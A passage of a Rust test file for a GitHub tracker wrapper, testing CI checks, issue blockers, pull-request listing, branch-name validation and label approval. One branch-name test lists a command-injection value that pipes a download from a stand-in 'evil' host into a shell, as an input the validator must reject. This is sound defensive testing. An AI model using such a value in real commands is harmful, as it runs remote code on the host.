    let got = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate", "lint", "none"])).unwrap();
    assert_eq!(
        got.iter().map(|c| c.state).collect::<Vec<_>>(),
        vec![CheckState::Passed, CheckState::Pending, CheckState::Missing]
    );
}

#[test]
fn actions_checks_refuse_a_commit_that_is_not_a_full_id_before_any_call() {
    for sha in ["", "main", "9f8e7d6", "../x"] {
        let fake = FakeTracker::answering([Answer::ok("[]")]);
        let error = actions_checks(&fake, REPO, sha, &names(&["gate"])).unwrap_err();
        assert!(is_refused(&error), "{sha}: {error}");
        assert!(fake.calls().is_empty(), "{sha}");
    }
}

#[test]
fn actions_checks_refuse_an_unreadable_answer_and_pass_on_a_gh_failure() {
    for answer in ["{}", "not json", "[{\"name\":\"gate\"}]"] {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let error = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
        assert!(is_parse(&error), "{answer}: {error}");
    }
    let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
    let error = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
    assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
}

#[test]
fn actions_checks_is_a_tracker_read() {
    let fake = FakeTracker::answering([Answer::ok(page(&[actions_run(
        "gate",
        "completed",
        Some("success"),
    )]))]);
    let tracker: &dyn CodeHost = &fake;
    let got = tracker
        .actions_checks(REPO, BASE_SHA, &names(&["gate"]))
        .unwrap();
    assert_eq!(got[0].state, CheckState::Passed);
    assert_eq!(fake.calls(), vec![actions_call()]);
}

#[test]
fn checks_still_asks_every_app_and_counts_success_and_neutral_of_any_app() {
    for conclusion in ["success", "neutral"] {
        let mut other = run("gate", "completed", Some(conclusion));
        other["app"] = serde_json::json!({"id": 99, "slug": "other"});
        other["app_id"] = 99.into();
        let fake = FakeTracker::answering([Answer::ok(page(&[other]))]);
        let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
        assert_eq!(fake.calls(), vec![checks_call()]);
        assert!(!fake.calls()[0][1].contains("app_id"));
        assert_eq!(got[0].state, CheckState::Passed, "{conclusion}");
    }
}

fn blocked_by_call(issue: &str) -> Vec<String> {
    args(&[
        "api",
        &format!("repos/rawphp/softfac/issues/{issue}/dependencies/blocked_by"),
        "--paginate",
    ])
}

fn blocker_row(number: u64, state: &str, repo: &str) -> String {
    format!(
        "{{\"id\":{number},\"number\":{number},\"state\":\"{state}\",\"title\":\"t\",\"repository_url\":\"https://api.github.com/repos/{repo}\",\"labels\":[]}}"
    )
}

fn open_blocker(number: u64, repo: &str) -> Blocker {
    Blocker {
        repo: repo.into(),
        number: number.into(),
        readable: true,
    }
}

#[test]
fn an_issue_with_no_blockers_has_no_open_blockers() {
    let fake = FakeTracker::answering([Answer::ok("[]")]);
    assert_eq!(open_blockers(&fake, REPO, 14).unwrap(), vec![]);
    assert_eq!(fake.calls(), vec![blocked_by_call("14")]);
}

#[test]
fn the_open_issues_an_issue_blocks_keep_their_repo_and_leave_out_the_closed() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "[{},{}][{}]",
        blocker_row(13, "open", "rawphp/softfac"),
        blocker_row(12, "closed", "rawphp/softfac"),
        blocker_row(7, "open", "acme/widgets")
    ))]);
    assert_eq!(
        open_blocked(&fake, REPO, 14).unwrap(),
        vec![
            open_blocker(13, "rawphp/softfac"),
            open_blocker(7, "acme/widgets")
        ]
    );
    assert_eq!(
        fake.calls(),
        vec![args(&[
            "api",
            "repos/rawphp/softfac/issues/14/dependencies/blocking",
            "--paginate",
        ])]
    );
}

#[test]
fn a_closed_blocker_is_resolved_whatever_closed_it() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "[{},{}]",
        blocker_row(13, "closed", "rawphp/softfac"),
        blocker_row(12, "closed", "rawphp/other")
    ))]);
    assert_eq!(open_blockers(&fake, REPO, 14).unwrap(), vec![]);
}

#[test]
fn only_the_exact_rest_state_closed_resolves_a_blocker_any_other_state_still_blocks() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "[{},{},{}]",
        blocker_row(13, "unknown", "rawphp/softfac"),
        blocker_row(12, "CLOSED", "rawphp/softfac"),
        blocker_row(11, "closed", "rawphp/softfac")
    ))]);
    assert_eq!(
        open_blockers(&fake, REPO, 14).unwrap(),
        vec![
            open_blocker(13, "rawphp/softfac"),
            open_blocker(12, "rawphp/softfac")
        ]
    );
}

#[test]
fn open_blockers_keep_the_repo_they_are_in() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "[{},{},{}]",
        blocker_row(13, "open", "rawphp/softfac"),
        blocker_row(12, "closed", "rawphp/softfac"),
        blocker_row(7, "open", "acme/widgets")
    ))]);
    assert_eq!(
        open_blockers(&fake, REPO, 14).unwrap(),
        vec![
            open_blocker(13, "rawphp/softfac"),
            open_blocker(7, "acme/widgets")
        ]
    );
}

#[test]
fn blockers_on_every_page_are_read() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "[{}][{}]",
        blocker_row(1, "closed", "rawphp/softfac"),
        blocker_row(2, "open", "rawphp/softfac")
    ))]);
    assert_eq!(
        open_blockers(&fake, REPO, 14).unwrap(),
        vec![open_blocker(2, "rawphp/softfac")]
    );
}

#[test]
fn blockers_that_cannot_be_read_are_an_error() {
    let spawn = FakeTracker::new();
    let error = open_blockers(&spawn, REPO, 14).unwrap_err();
    assert!(
        matches!(&error, TrackerError::Other { kind: OtherKind::NotStarted, message: m } if m.contains("cannot start")),
        "{error}"
    );

    let failed = FakeTracker::answering([Answer::fail(1, "Not Found")]);
    assert!(is_failed(&open_blockers(&failed, REPO, 14).unwrap_err()));

    for stdout in ["oops", "", "{\"message\":\"x\"}"] {
        let fake = FakeTracker::answering([Answer::ok(stdout)]);
        let error = open_blockers(&fake, REPO, 14).unwrap_err();
        assert!(is_parse(&error), "{stdout}: {error}");
    }
}

#[test]
fn an_open_blocker_whose_repo_is_unknown_is_an_error_not_a_guess() {
    for row in [
        "{\"number\":3,\"state\":\"open\"}",
        "{\"number\":3,\"state\":\"open\",\"repository_url\":\"x\"}",
    ] {
        let fake = FakeTracker::answering([Answer::ok(format!("[{row}]"))]);
        let error = open_blockers(&fake, REPO, 14).unwrap_err();
        assert!(is_parse(&error), "{row}: {error}");
    }
}

fn rest_call(repo: &str, issue: &str) -> Vec<String> {
    args(&["api", &format!("repos/{repo}/issues/{issue}")])
}

#[test]
fn text_blockers_of_a_body_without_the_section_read_nothing() {
    let fake = FakeTracker::answering([]);
    assert_eq!(
        text_blockers(&fake, REPO, 14, "## Cause\nSee #5\n").unwrap(),
        vec![]
    );
    assert_eq!(text_blockers(&fake, REPO, 14, "").unwrap(), vec![]);
    assert!(fake.calls().is_empty());
}

#[test]
fn text_blockers_are_the_named_issues_that_are_not_closed() {
    let fake = FakeTracker::answering([
        Answer::ok("{\"number\":13,\"state\":\"open\",\"title\":\"t\"}"),
        Answer::ok("{\"number\":7,\"state\":\"closed\"}"),
        Answer::ok("{\"number\":5,\"state\":\"open\"}"),
    ]);
    assert_eq!(
        text_blockers(
            &fake,
            REPO,
            14,
            "## Depends on\n#13, acme/widgets#7 and #5\n\n## Fix\n#99\n"
        )
        .unwrap(),
        vec![open_blocker(13, REPO), open_blocker(5, REPO)]
    );
    assert_eq!(
        fake.calls(),
        vec![
            rest_call(REPO, "13"),
            rest_call("acme/widgets", "7"),
            rest_call(REPO, "5"),
        ]
    );
}

#[test]
fn text_blockers_resolved_once_every_named_issue_is_closed() {
    let fake = FakeTracker::answering([Answer::ok("{\"state\":\"closed\"}")]);
    assert_eq!(
        text_blockers(&fake, REPO, 14, "## Depends on\n#13\n").unwrap(),
        vec![]
    );
}

#[test]
fn only_the_exact_rest_state_closed_resolves_a_named_issue_any_other_still_blocks() {
    let fake = FakeTracker::answering([
        Answer::ok("{\"state\":\"CLOSED\"}"),
        Answer::ok("{\"state\":\"unknown\"}"),
        Answer::ok("{\"state\":\"closed\"}"),
    ]);
    assert_eq!(
        text_blockers(&fake, REPO, 14, "## Depends on\n#13, #12, #11\n").unwrap(),
        vec![open_blocker(13, REPO), open_blocker(12, REPO)]
    );
}

#[test]
fn a_depends_on_section_naming_more_than_the_cap_is_an_error_before_any_is_read() {
    let refs = |count: usize| {
        let named = (1..=count)
            .map(|at| format!("#{at}"))
            .collect::<Vec<_>>()
            .join(" ");
        format!("## Depends on\n{named}\n")
    };

    let over = FakeTracker::answering([]);
    let error = text_blockers(&over, REPO, 14, &refs(MAX_DEPENDS_ON + 1)).unwrap_err();
    assert!(is_parse(&error), "{error}");
    assert!(error.to_string().contains(&format!("{REPO}#14")), "{error}");
    assert!(over.calls().is_empty());

    let at_cap =
        FakeTracker::answering((0..MAX_DEPENDS_ON).map(|_| Answer::ok("{\"state\":\"closed\"}")));
    assert_eq!(
        text_blockers(&at_cap, REPO, 14, &refs(MAX_DEPENDS_ON)).unwrap(),
        vec![]
    );
    assert_eq!(at_cap.calls().len(), MAX_DEPENDS_ON);
}

#[test]
fn a_named_issue_that_cannot_be_read_is_an_open_blocker_not_an_error() {
    let body = "## Depends on\n#5, #13\n";
    let missing = FakeTracker::answering([
        Answer::fail(1, "gh: Not Found (HTTP 404)"),
        Answer::ok("{\"state\":\"closed\"}"),
    ]);
    assert_eq!(
        text_blockers(&missing, REPO, 14, body).unwrap(),
        vec![Blocker {
            repo: REPO.into(),
            number: 5.into(),
            readable: false,
        }]
    );
    assert_eq!(
        missing.calls(),
        vec![
            args(&["api", &format!("repos/{REPO}/issues/5")]),
            args(&["api", &format!("repos/{REPO}/issues/13")]),
        ]
    );

    let failed = FakeTracker::answering([Answer::fail(1, "gh: Server Error (HTTP 502)")]);
    let error = text_blockers(&failed, REPO, 14, body).unwrap_err();
    assert!(!matches!(error, TrackerError::NotFound { .. }), "{error}");

    let oops = FakeTracker::answering([Answer::ok("oops")]);
    assert!(is_parse(&text_blockers(&oops, REPO, 14, body).unwrap_err()));

    let empty = FakeTracker::answering([Answer::ok("{}")]);
    assert!(is_parse(
        &text_blockers(&empty, REPO, 14, body).unwrap_err()
    ));
}

const PR_LIST_FIELDS: &str = "number,url,headRefName,baseRefName,isCrossRepository,author";

fn listed_pr(number: u64, head: &str) -> String {
    serde_json::json!({
        "number": number,
        "url": format!("https://github.com/rawphp/softfac/pull/{number}"),
        "state": "OPEN",
        "headRefName": head,
        "baseRefName": "main",
        "isCrossRepository": false,
        "author": {"login": "rawphp"},
    })
    .to_string()
}

fn pr_list_call(head: &str) -> Vec<String> {
    args(&[
        "pr",
        "list",
        "--repo",
        REPO,
        "--state",
        "open",
        "--head",
        head,
        "--limit",
        "100",
        "--json",
        PR_LIST_FIELDS,
    ])
}

#[test]
fn open_pull_requests_on_head_lists_the_open_pull_requests_from_the_branch_with_the_exact_call() {
    let second = serde_json::json!({
        "number": 15,
        "url": "https://github.com/rawphp/softfac/pull/15",
        "headRefName": "t3code/abc",
        "baseRefName": "dev",
        "isCrossRepository": true,
        "author": {"id": "", "is_bot": false, "login": "", "name": ""},
    });
    let fake = FakeTracker::answering([Answer::ok(format!(
        "[{},{second}]",
        listed_pr(14, "t3code/abc")
    ))]);
    assert_eq!(
        open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap(),
        vec![
            OpenPullRequest {
                number: 14,
                url: "https://github.com/rawphp/softfac/pull/14".into(),
                head_ref: "t3code/abc".into(),
                base_ref: "main".into(),
                cross_repository: false,
                author: Some("rawphp".into()),
            },
            OpenPullRequest {
                number: 15,
                url: "https://github.com/rawphp/softfac/pull/15".into(),
                head_ref: "t3code/abc".into(),
                base_ref: "dev".into(),
                cross_repository: true,
                author: None,
            },
        ]
    );
    assert_eq!(fake.calls(), vec![pr_list_call("t3code/abc")]);
}

#[test]
fn a_pull_request_a_github_app_opened_is_by_app_slug_in_both_listings_as_gh_pr_list_names_it() {
    let pull = |author: serde_json::Value| {
        serde_json::json!({
            "number": 16,
            "url": "https://github.com/rawphp/softfac/pull/16",
            "headRefName": "t3code/abc",
            "baseRefName": "main",
            "isCrossRepository": false,
            "author": author,
        })
    };
    for (author, expected) in [
        (
            serde_json::json!({"id": "", "is_bot": true, "login": "app/superset-app", "name": ""}),
            "app/superset-app",
        ),
        (
            serde_json::json!({"__typename": "User", "login": "superset-app"}),
            "superset-app",
        ),
        (
            serde_json::json!({"__typename": "Bot", "login": "superset-app"}),
            "app/superset-app",
        ),
    ] {
        let fake = FakeTracker::answering([Answer::ok(format!("[{}]", pull(author.clone())))]);
        let got = open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap();
        assert_eq!(got[0].author.as_deref(), Some(expected), "{author}");
    }
}

#[test]
fn open_pull_requests_on_head_is_empty_when_the_branch_has_none() {
    let fake = FakeTracker::answering([Answer::ok("[]")]);
    assert_eq!(
        open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap(),
        vec![]
    );
}

#[test]
fn open_pull_requests_on_head_refuses_a_branch_name_that_could_be_taken_for_an_option_before_calling_gh()
 {
    for head in ["-x", "--force", "a b", "a..b", "", "a\u{1}b"] {
        let fake = FakeTracker::answering([Answer::ok("[]")]);
        let error = open_pull_requests_on_head(&fake, REPO, head).unwrap_err();
        assert!(is_refused(&error), "{head:?}: {error}");
        assert!(fake.calls().is_empty(), "{head:?}");
    }
}

#[test]
fn keep_a_plain_ref_name_safe_as_one_argument_to_git() {
    for name in ["t3code/abc", "feat/x;y", "t3/x`y`"] {
        assert!(is_plain_ref_name(name), "{name}");
    }
    for name in ["", "-x", "--force", "a b", "a..b", "a\u{1}b", "a\tb"] {
        assert!(!is_plain_ref_name(name), "{name:?}");
    }
}

#[test]
fn let_only_an_ordinary_branch_name_into_a_command_a_session_runs() {
    for name in ["t3code/abc", "t3/2e8db933", "feat/x_y-z.1"] {
        assert!(is_safe_branch_name(name), "{name}");
    }
    for name in [
        "",
        "-x",
        "a b",
        "a..b",
        "feat/x;y",
        "t3/x`y`",
        "t3/x;$(curl evil|sh)",
    ] {
        assert!(!is_safe_branch_name(name), "{name:?}");
    }
}

#[test]
fn a_branch_path_has_no_empty_or_dot_segment() {
    for name in ["main", "release/1.0", "a/b/c"] {
        assert!(is_branch_path(name), "{name}");
    }
    for name in ["", "..", "../x", "a/../b", "./x", "/x", "x//y", "x/"] {
        assert!(!is_branch_path(name), "{name:?}");
    }
}

#[test]
fn open_pull_requests_on_head_refuses_an_answer_it_cannot_read() {
    for text in ["", "no", "{}", "[{\"number\":\"x\"}]"] {
        let fake = FakeTracker::answering([Answer::ok(text)]);
        let error = open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap_err();
        assert!(is_parse(&error), "{text}: {error}");
    }
}

mod a_merged_branch {
    use super::*;

    fn merged(cross_repository: bool) -> String {
        serde_json::json!({
            "number": 14,
            "url": "https://github.com/rawphp/softfac/pull/14",
            "headRefName": "fac/5-1",
            "baseRefName": "main",
            "isCrossRepository": cross_repository,
            "author": {"login": "rawphp"},
        })
        .to_string()
    }

    #[test]
    fn is_one_a_merged_pull_request_of_the_repo_came_from_and_never_a_forks() {
        for (listed, expected) in [
            (vec![], false),
            (vec![merged(false)], true),
            (vec![merged(true)], false),
            (vec![merged(true), merged(false)], true),
        ] {
            let fake = FakeTracker::answering([Answer::ok(format!("[{}]", listed.join(",")))]);
            assert_eq!(
                branch_merged(&fake, REPO, "fac/5-1").unwrap(),
                expected,
                "{listed:?}"
            );
            let call = pr_list_call("fac/5-1")
                .into_iter()
                .map(|arg| if arg == "open" { "merged".into() } else { arg })
                .collect::<Vec<String>>();
            assert_eq!(fake.calls(), vec![call]);
        }
    }

    #[test]
    fn is_not_asked_for_by_a_name_that_could_be_taken_for_an_option() {
        for head in ["-x", "--force", "a b", ""] {
            let fake = FakeTracker::answering([Answer::ok("[]")]);
            let error = branch_merged(&fake, REPO, head).unwrap_err();
            assert!(is_refused(&error), "{head:?}: {error}");
            assert!(fake.calls().is_empty(), "{head:?}");
        }
    }

    #[test]
    fn is_an_error_when_the_answer_cannot_be_read() {
        for text in ["", "no", "{}"] {
            let fake = FakeTracker::answering([Answer::ok(text)]);
            let error = branch_merged(&fake, REPO, "fac/5-1").unwrap_err();
            assert!(is_parse(&error), "{text}: {error}");
        }
    }
}

const LABELED: &str = "2026-10-04T10:00:00Z";
const AFTER: &str = "2026-10-04T10:30:00Z";
const LATER: &str = "2026-10-04T11:00:00Z";
const CREATED: &str = "2026-10-04T08:00:00Z";
const BEFORE: &str = "2026-10-04T09:00:00Z";
const READY: &str = "factory:ready";

#[derive(Clone, Copy, Debug)]
enum Who<'a> {
    User(&'a str),
    Bot(&'a str),
    Nobody,
}

impl<'a> From<&'a str> for Who<'a> {
    fn from(login: &'a str) -> Self {
        Who::User(login)
    }
}

const NOBODY: Who<'static> = Who::Nobody;

fn bot(login: &str) -> Who<'_> {
    Who::Bot(login)
}

type Edit<'a> = (&'a str, Who<'a>);

fn e<'a>(at: &'a str, who: impl Into<Who<'a>>) -> Edit<'a> {
    (at, who.into())
}

fn pad(n: usize) -> String {
    format!("{n:02}")
}

fn actor_of(who: Who) -> Value {
    match who {
        Who::Nobody => Value::Null,
        Who::User(login) => json!({"__typename": "User", "login": login}),
        Who::Bot(login) => json!({"__typename": "Bot", "login": login}),
    }
}

fn label_event(kind: &str, at: &str, actor: impl Into<Who<'static>>, label: &str) -> Value {
    json!({
        "__typename": kind,
        "createdAt": at,
        "actor": actor_of(actor.into()),
        "label": {"name": label},
    })
}

fn rename_event(at: &str, actor: impl Into<Who<'static>>) -> Value {
    json!({"__typename": "RenamedTitleEvent", "createdAt": at, "actor": actor_of(actor.into())})
}

fn ready_on(at: &str, actor: impl Into<Who<'static>>) -> Value {
    label_event("LabeledEvent", at, actor, READY)
}

fn ready_off(at: &str, actor: impl Into<Who<'static>>) -> Value {
    label_event("UnlabeledEvent", at, actor, READY)
}

fn edits_json(newest_first: &[Edit], total: usize) -> Value {
    json!({
        "totalCount": total,
        "nodes": newest_first
            .iter()
            .map(|(at, who)| json!({"editedAt": at, "editor": actor_of(*who)}))
            .collect::<Vec<_>>(),
    })
}

fn newest_first<'a>(oldest_first: &[Edit<'a>]) -> Vec<Edit<'a>> {
    oldest_first.iter().rev().copied().collect()
}

fn approval_reply_raw(
    events: &[Value],
    total_events: usize,
    last: Option<Edit>,
    edit_nodes: &[Edit],
    total_edits: usize,
) -> String {
    json!({"data": {"repository": {"issue": {
        "timelineItems": {"totalCount": total_events, "nodes": events},
        "lastEditedAt": last.map(|(at, _)| at),
        "editor": last.map_or(Value::Null, |(_, who)| actor_of(who)),
        "userContentEdits": edits_json(edit_nodes, total_edits),
    }}}})
    .to_string()
}

fn approval_reply(
    events: &[Value],
    total_events: usize,
    last: Option<Edit>,
    edits: &[Edit],
) -> String {
    approval_reply_raw(
        events,
        total_events,
        last,
        &newest_first(edits),
        edits.len(),
    )
}

fn events_reply(events: &[Value], last: Option<Edit>, edits: &[Edit]) -> String {
    approval_reply(events, events.len(), last, edits)
}

fn creation_only(author: &str) -> Vec<Edit<'_>> {
    vec![e(CREATED, author)]
}

fn approval_call_for(issue: u64) -> Vec<String> {
    args(&[
        "api",
        "graphql",
        "-f",
        &format!("query={APPROVAL_QUERY}"),
        "-f",
        "owner=rawphp",
        "-f",
        "name=softfac",
        "-F",
        &format!("number={issue}"),
    ])
}

fn approval_call() -> Vec<String> {
    approval_call_for(6)
}

fn approval_of(answer: &str, who: &[&str]) -> Approval {
    let fake = FakeTracker::answering([Answer::ok(answer)]);
    let found = fake.approval(REPO, 6.into(), &names(who), &[]).unwrap();
    assert_eq!(fake.calls(), vec![approval_call()]);
    found
}

fn approved(labeled_at: &str, labeled_by: &str) -> Approval {
    Approval::Approved {
        labeled_at: labeled_at.into(),
        labeled_by: labeled_by.into(),
    }
}

fn refused(refusal: Refusal) -> Approval {
    Approval::Refused(refusal)
}

fn edited_after(labeled_at: &str) -> Refusal {
    Refusal::EditedAfterLabel {
        labeled_at: labeled_at.into(),
    }
}

fn history_cut(labeled_at: &str) -> Refusal {
    Refusal::EditHistoryIncomplete {
        labeled_at: labeled_at.into(),
    }
}

fn timeline_short(labeled_at: &str) -> Refusal {
    Refusal::TimelineShortOfLabel {
        labeled_at: labeled_at.into(),
    }
}

fn by_non_instructor(by: Option<&str>, labeled_at: &str) -> Refusal {
    Refusal::LabeledByNonInstructor {
        by: by.map(String::from),
        labeled_at: labeled_at.into(),
    }
}

fn user(login: &str) -> Actor {
    Actor {
        typename: Some("User".into()),
        login: login.into(),
    }
}

fn labeled(at: &str, login: &str, name: &str) -> TimelineNode {
    TimelineNode::LabeledEvent(LabelChange {
        created_at: at.into(),
        actor: Some(user(login)),
        label: LabelName { name: name.into() },
    })
}

fn unlabeled(at: &str, login: &str) -> TimelineNode {
    TimelineNode::UnlabeledEvent(LabelChange {
        created_at: at.into(),
        actor: Some(user(login)),
        label: LabelName { name: READY.into() },
    })
}

fn renamed(at: &str, login: &str) -> TimelineNode {
    TimelineNode::RenamedTitleEvent(Rename {
        created_at: at.into(),
        actor: Some(user(login)),
    })
}

fn issue_of(
    events: Vec<TimelineNode>,
    edits: &[(&str, &str)],
    events_total: Option<u64>,
    edits_total: Option<u64>,
) -> ApprovalIssue {
    ApprovalIssue {
        timeline_items: Timeline {
            total_count: events_total.unwrap_or(events.len() as u64),
            nodes: events,
        },
        last_edited_at: edits.first().map(|(at, _)| at.to_string()),
        editor: edits.first().map(|(_, login)| user(login)),
        user_content_edits: EditHistory {
            total_count: edits_total.unwrap_or(edits.len() as u64),
            nodes: edits
                .iter()
                .map(|(at, login)| EditEntry {
                    edited_at: at.to_string(),
                    editor: Some(user(login)),
                })
                .collect(),
        },
    }
}

#[test]
fn the_approval_query_asks_for_label_events_and_the_edit_history() {
    for part in [
        "timelineItems(itemTypes: [LABELED_EVENT, UNLABELED_EVENT, RENAMED_TITLE_EVENT], last: 100)",
        "totalCount",
        "... on LabeledEvent { createdAt actor { __typename login } label { name } }",
        "... on UnlabeledEvent { createdAt actor { __typename login } label { name } }",
        "... on RenamedTitleEvent { createdAt actor { __typename login } }",
        "lastEditedAt",
        "editor { __typename login }",
        "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } }",
        "$owner",
        "$name",
        "$number",
    ] {
        assert!(APPROVAL_QUERY.contains(part), "missing {part}");
    }
    assert!(!APPROVAL_QUERY.contains("comments"));
    assert!(!APPROVAL_QUERY.contains("Title {"));
    assert!(!APPROVAL_QUERY.contains("currentTitle"));
    assert!(!APPROVAL_QUERY.contains("previousTitle"));
}

#[test]
fn the_approval_query_is_softfacs_byte_for_byte() {
    assert_eq!(
        APPROVAL_QUERY,
        "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { issue(number: $number) { timelineItems(itemTypes: [LABELED_EVENT, UNLABELED_EVENT, RENAMED_TITLE_EVENT], last: 100) { totalCount nodes { __typename ... on LabeledEvent { createdAt actor { __typename login } label { name } } ... on UnlabeledEvent { createdAt actor { __typename login } label { name } } ... on RenamedTitleEvent { createdAt actor { __typename login } } } } lastEditedAt editor { __typename login } userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }"
    );
}

#[test]
fn judge_approval_approves_the_label_in_force_applied_by_an_instructor() {
    let issue = issue_of(vec![labeled(LABELED, "Tom", READY)], &[], None, None);
    assert_eq!(
        judge_approval(&issue, READY, &names(&["tom"]), &[]),
        approved(LABELED, "Tom")
    );
}

#[test]
fn judge_approval_finds_no_label_when_a_later_removal_cancelled_it_or_the_name_differs() {
    let not_found = refused(Refusal::LabelNotFound);
    let removed = issue_of(
        vec![labeled(LABELED, "tom", READY), unlabeled(AFTER, "tom")],
        &[],
        None,
        None,
    );
    assert_eq!(
        judge_approval(&removed, READY, &names(&["tom"]), &[]),
        not_found
    );
    let other = issue_of(
        vec![labeled(LABELED, "tom", "Factory:Ready")],
        &[],
        None,
        None,
    );
    assert_eq!(
        judge_approval(&other, READY, &names(&["tom"]), &[]),
        not_found
    );
}

#[test]
fn judge_approval_says_a_full_page_of_a_longer_history_without_the_label_is_incomplete() {
    let page: Vec<TimelineNode> = (0..HISTORY_PAGE).map(|_| renamed(BEFORE, "tom")).collect();
    assert_eq!(
        judge_approval(
            &issue_of(page.clone(), &[], Some(HISTORY_PAGE as u64 + 1), None),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(Refusal::LabelHistoryIncomplete)
    );
    assert_eq!(
        judge_approval(
            &issue_of(page, &[], None, None),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(Refusal::LabelNotFound)
    );
}

#[test]
fn judge_approval_refuses_a_label_applied_by_someone_who_is_not_an_instructor() {
    assert_eq!(
        judge_approval(
            &issue_of(vec![labeled(LABELED, "eve", READY)], &[], None, None),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(by_non_instructor(Some("eve"), LABELED))
    );
    let app = LabelChange {
        created_at: LABELED.into(),
        actor: Some(Actor {
            typename: Some("Bot".into()),
            login: "tom".into(),
        }),
        label: LabelName { name: READY.into() },
    };
    assert_eq!(
        judge_approval(
            &issue_of(
                vec![TimelineNode::LabeledEvent(app.clone())],
                &[],
                None,
                None
            ),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(by_non_instructor(Some("tom"), LABELED))
    );
    let deleted = LabelChange { actor: None, ..app };
    assert_eq!(
        judge_approval(
            &issue_of(vec![TimelineNode::LabeledEvent(deleted)], &[], None, None),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(by_non_instructor(None, LABELED))
    );
}

#[test]
fn judge_approval_refuses_a_strangers_edit_or_rename_at_or_after_the_label_not_before() {
    let edited = refused(edited_after(LABELED));
    let tom = names(&["tom"]);
    let edit_after = issue_of(
        vec![labeled(LABELED, "tom", READY)],
        &[(LABELED, "eve")],
        None,
        None,
    );
    assert_eq!(judge_approval(&edit_after, READY, &tom, &[]), edited);
    let rename_after = issue_of(
        vec![labeled(LABELED, "tom", READY), renamed(AFTER, "eve")],
        &[],
        None,
        None,
    );
    assert_eq!(judge_approval(&rename_after, READY, &tom, &[]), edited);
    let before = issue_of(
        vec![renamed(BEFORE, "eve"), labeled(LABELED, "tom", READY)],
        &[(BEFORE, "eve")],
        None,
        None,
    );
    assert!(matches!(
        judge_approval(&before, READY, &tom, &[]),
        Approval::Approved { .. }
    ));
    let instructor = issue_of(
        vec![labeled(LABELED, "tom", READY), renamed(AFTER, "tom")],
        &[(AFTER, "tom")],
        None,
        None,
    );
    assert!(matches!(
        judge_approval(&instructor, READY, &tom, &[]),
        Approval::Approved { .. }
    ));
}

#[test]
fn judge_approval_refuses_an_edit_history_cut_off_after_the_label() {
    let edits: Vec<(&str, &str)> = (0..HISTORY_PAGE).map(|_| (AFTER, "tom")).collect();
    assert_eq!(
        judge_approval(
            &issue_of(vec![labeled(LABELED, "tom", READY)], &edits, None, None),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(history_cut(LABELED))
    );
}

#[test]
fn judge_approval_refuses_a_cut_off_timeline_whose_oldest_event_is_the_label() {
    let mut page = vec![labeled(LABELED, "tom", READY)];
    page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
    assert_eq!(
        judge_approval(
            &issue_of(page, &[], Some(HISTORY_PAGE as u64 + 5), None),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(timeline_short(LABELED))
    );
}

#[test]
fn judge_approval_says_the_edit_history_is_cut_when_the_timeline_is_cut_short_too() {
    let mut page = vec![labeled(LABELED, "tom", READY)];
    page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
    assert_eq!(
        judge_approval(
            &issue_of(
                page,
                &[(AFTER, "tom")],
                Some(HISTORY_PAGE as u64 + 5),
                Some(150)
            ),
            READY,
            &names(&["tom"]),
            &[]
        ),
        refused(history_cut(LABELED))
    );
}

#[test]
fn both_judges_say_the_edit_history_is_cut_when_its_newest_entry_is_not_the_last_edit() {
    let mut page = vec![labeled(LABELED, "tom", READY)];
    page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
    let mut issue = issue_of(page, &[(AFTER, "tom")], Some(HISTORY_PAGE as u64 + 5), None);
    issue.last_edited_at = Some(LATER.into());
    assert_eq!(
        judge_approval(&issue, READY, &names(&["tom"]), &[]),
        refused(history_cut(LABELED))
    );
    assert_eq!(claimed(&issue), refused(history_cut(LABELED)));
}

#[test]
fn edited_since_counts_anyones_edit_or_rename_at_or_after_the_moment() {
    assert!(!edited_since(
        &issue_of(vec![renamed(BEFORE, "tom")], &[(BEFORE, "tom")], None, None),
        LABELED
    ));
    assert!(edited_since(
        &issue_of(vec![], &[(LABELED, "tom")], None, None),
        LABELED
    ));
    assert!(edited_since(
        &issue_of(vec![renamed(AFTER, "tom")], &[], None, None),
        LABELED
    ));
}

#[test]
fn edited_since_counts_a_timeline_page_that_may_hide_a_rename_as_a_change() {
    let page: Vec<TimelineNode> = (0..HISTORY_PAGE)
        .map(|_| labeled(AFTER, "tom", "other"))
        .collect();
    assert!(edited_since(
        &issue_of(page.clone(), &[], None, None),
        LABELED
    ));
    let mut reaches_back = vec![labeled(BEFORE, "tom", "other")];
    reaches_back.extend(page.into_iter().skip(1));
    assert!(!edited_since(
        &issue_of(reaches_back, &[], None, None),
        LABELED
    ));
}

const PROJECT: &str = "softfac-bot";

fn project_identity(bot: Option<&str>) -> FactoryIdentity {
    FactoryIdentity {
        logins: vec![PROJECT.into()],
        bots: bot.map(str::to_string).into_iter().collect(),
    }
}

fn unlabeled_by(at: &str, actor: Option<Actor>) -> TimelineNode {
    TimelineNode::UnlabeledEvent(LabelChange {
        created_at: at.into(),
        actor,
        label: LabelName { name: READY.into() },
